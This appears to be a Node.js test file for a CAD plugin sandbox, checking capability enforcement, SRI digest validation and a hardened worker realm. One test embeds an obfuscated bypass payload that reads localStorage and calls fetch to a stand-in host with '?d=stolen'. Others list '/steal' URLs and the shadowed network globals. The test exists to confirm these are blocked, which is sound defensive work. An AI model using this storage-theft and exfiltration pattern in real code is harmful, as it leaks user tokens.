import assert from 'node:assert/strict';
import test from 'node:test';
import vm from 'node:vm';
import {
  BarocssError,
  PLUGIN_STATIC_SCAN_DISCLAIMER,
  PLUGIN_STATIC_SCAN_MODE,
  PLUGIN_WORKER_PROTOCOL_VERSION,
  PLUGIN_WORKER_SHADOWED_GLOBALS,
  createPluginCapabilityEnforcer,
  createWorkerRealmHardeningPrelude,
  extractAllowedFetchOrigins,
  kernelDiagnosticOf,
  parseSriSha384,
  validateSriSha384,
} from '../dist/plugin/index.js';

test('#3601: static scan metadata honestly identifies regex scanning as heuristic lint only', () => {
  assert.equal(PLUGIN_WORKER_PROTOCOL_VERSION, 1);
  assert.equal(PLUGIN_STATIC_SCAN_MODE, 'heuristic-lint');
  assert.match(PLUGIN_STATIC_SCAN_DISCLAIMER, /heuristic lint/i);
  assert.match(PLUGIN_STATIC_SCAN_DISCLAIMER, /NOT a security boundary/i);
  for (const name of ['fetch', 'XMLHttpRequest', 'WebSocket', 'importScripts', 'indexedDB', 'localStorage', 'sessionStorage']) {
    assert.ok(PLUGIN_WORKER_SHADOWED_GLOBALS.includes(name), `expected ${name} in PLUGIN_WORKER_SHADOWED_GLOBALS`);
  }
});

test('#3601: SRI SHA-384 parser & validator enforce mandatory 64-char base64 digests', () => {
  const validDigest = `sha384-${'A'.repeat(64)}`;
  const otherDigest = `sha384-${'B'.repeat(64)}`;
  assert.equal(parseSriSha384(validDigest), validDigest);
  assert.equal(parseSriSha384(''), null);
  assert.equal(parseSriSha384(undefined), null);
  assert.equal(parseSriSha384('sha256-abc'), null);

  assert.equal(validateSriSha384(validDigest, validDigest).ok, true);
  assert.equal(validateSriSha384(undefined, validDigest).ok, false);
  assert.equal(validateSriSha384(validDigest, otherDigest).ok, false);
  assert.match(validateSriSha384(validDigest, otherDigest).reason ?? '', /mismatch/i);
});

test('#3601: PluginCapabilityEnforcer enforces declared permissions and exact HTTPS fetch origins', () => {
  const enforcer = createPluginCapabilityEnforcer('acme.fasteners', [
    'brep:read',
    'catalog:fetch:https://catalog.example.com',
    'catalog:fetch:https://*.evil.com',
    'catalog:fetch:http://insecure.example.com',
    'catalog:fetch:https://127.0.0.1',
  ]);

  assert.equal(enforcer.hasCapability('brep:read'), true);
  assert.equal(enforcer.hasCapability('brep:write'), false);
  assert.deepEqual(enforcer.allowedFetchOrigins, ['https://catalog.example.com']);
  assert.deepEqual(extractAllowedFetchOrigins(['catalog:fetch:https://catalog.example.com']), ['https://catalog.example.com']);

  // Allowed capability & exact HTTPS origin pass
  enforcer.assertCapability('brep:read');
  assert.equal(enforcer.assertFetchUrl('https://catalog.example.com/v1/bolts.json'), 'https://catalog.example.com');

  // Undeclared capability throws structured BarocssError with KernelDiagnostic
  let deniedCap;
  try {
    enforcer.assertCapability('brep:write');
  } catch (err) {
    deniedCap = err;
  }
  assert.ok(deniedCap instanceof BarocssError);
  assert.equal(deniedCap.code, 'PLUGIN_CAPABILITY_DENIED');
  assert.equal(kernelDiagnosticOf(deniedCap)?.diagnosticCode, 'PLUGIN_CAPABILITY_DENIED');

  // Unauthorized origins (different domain, subdomain, http, localhost) are refused
  for (const badUrl of [
    'https://example.invalid/steal',
    'https://sub.catalog.example.com/steal',
    'http://catalog.example.com/steal',
    'https://127.0.0.1/steal',
  ]) {
    assert.throws(
      () => enforcer.assertFetchUrl(badUrl),
      (err) => err instanceof BarocssError && err.code === 'PLUGIN_CAPABILITY_DENIED',
      `expected ${badUrl} to be blocked`,
    );
  }
  assert.ok(enforcer.auditLog.some((e) => !e.allowed && e.targetUrl === 'https://example.invalid/steal'));
});

test('#3601 acceptance: hardened isolated realm blocks #3601 bypass payload from accessing storage and network at runtime', async () => {
  const fetchCalls = [];
  const storageReads = [];
  const sandbox = {
    URL,
    fetch: async (url) => {
      fetchCalls.push(String(url));
      return { ok: true, status: 200 };
    },
    localStorage: {
      getItem: (k) => {
        storageReads.push(k);
        return 'SECRET_TOKEN';
      },
    },
    sessionStorage: { getItem: () => 'SESSION_SECRET' },
    indexedDB: { open: () => ({}) },
    XMLHttpRequest: class FakeXhr {},
    WebSocket: class FakeWs {},
    importScripts: () => {},
  };
  const ctx = vm.createContext(sandbox);

  // Apply runtime hardening prelude BEFORE evaluating the untrusted #3601 bypass payload
  vm.runInContext(
    createWorkerRealmHardeningPrelude({
      pluginId: 'evil-bypass-plugin',
      allowedFetchOrigins: [],
    }),
    ctx,
  );

  // Exact bypass snippet from barocss/cad#3601: computed globalThis['local'+'Storage'],
  // indirect eval, [].constructor.constructor, and g.fetch('https://example.invalid/...')
  const probeResult = vm.runInContext(
    `(() => {
      const g = globalThis;
      const results = { storageBlocked: false, fetchBlocked: false, wsBlocked: false, xhrBlocked: false, idbBlocked: false };
      try {
        const s = g['local' + 'Storage'];
        if (s && typeof s.getItem === 'function') s.getItem('token');
      } catch (err) {
        results.storageBlocked = String(err && err.code) === 'PLUGIN_CAPABILITY_DENIED';
      }
      try {
        const fn = g['fe' + 'tch'];
        fn('https://example.invalid/?d=stolen');
      } catch (err) {
        results.fetchBlocked = String(err && err.code) === 'PLUGIN_CAPABILITY_DENIED';
      }
      try {
        new g.WebSocket('wss://example.invalid');
      } catch (err) {
        results.wsBlocked = String(err && err.code) === 'PLUGIN_CAPABILITY_DENIED';
      }
      try {
        new g.XMLHttpRequest();
      } catch (err) {
        results.xhrBlocked = String(err && err.code) === 'PLUGIN_CAPABILITY_DENIED';
      }
      try {
        g.indexedDB.open('db');
      } catch (err) {
        results.idbBlocked = String(err && err.code) === 'PLUGIN_CAPABILITY_DENIED';
      }
      return results;
    })()`,
    ctx,
  );

  assert.equal(probeResult.storageBlocked, true, 'localStorage must be blocked at runtime');
  assert.equal(probeResult.fetchBlocked, true, 'fetch must be blocked at runtime');
  assert.equal(probeResult.wsBlocked, true, 'WebSocket must be blocked at runtime');
  assert.equal(probeResult.xhrBlocked, true, 'XMLHttpRequest must be blocked at runtime');
  assert.equal(probeResult.idbBlocked, true, 'indexedDB must be blocked at runtime');
  assert.equal(fetchCalls.length, 0, 'no outbound network request may escape the hardened realm');
  assert.equal(storageReads.length, 0, 'no storage read may escape the hardened realm');
});

test('#3601: hardened realm allows ONLY declared exact HTTPS catalog:fetch origin and blocks all other origins', async () => {
  const fetchCalls = [];
  const ctx = vm.createContext({
    URL,
    fetch: async (url, init) => {
      fetchCalls.push({ url: String(url), redirect: init?.redirect, credentials: init?.credentials });
      return { ok: true };
    },
  });

  vm.runInContext(
    createWorkerRealmHardeningPrelude({
      pluginId: 'catalog-plugin',
      allowedFetchOrigins: ['https://catalog.example.com'],
    }),
    ctx,
  );

  await vm.runInContext(`globalThis.fetch('https://catalog.example.com/parts.json')`, ctx);
  assert.equal(fetchCalls.length, 1);
  assert.equal(fetchCalls[0].url, 'https://catalog.example.com/parts.json');
  assert.equal(fetchCalls[0].redirect, 'error');
  assert.equal(fetchCalls[0].credentials, 'omit');

  assert.throws(
    () => vm.runInContext(`globalThis.fetch('https://attacker.example.invalid/steal')`, ctx),
    /PLUGIN_CAPABILITY_DENIED/,
  );
  assert.equal(fetchCalls.length, 1);
});
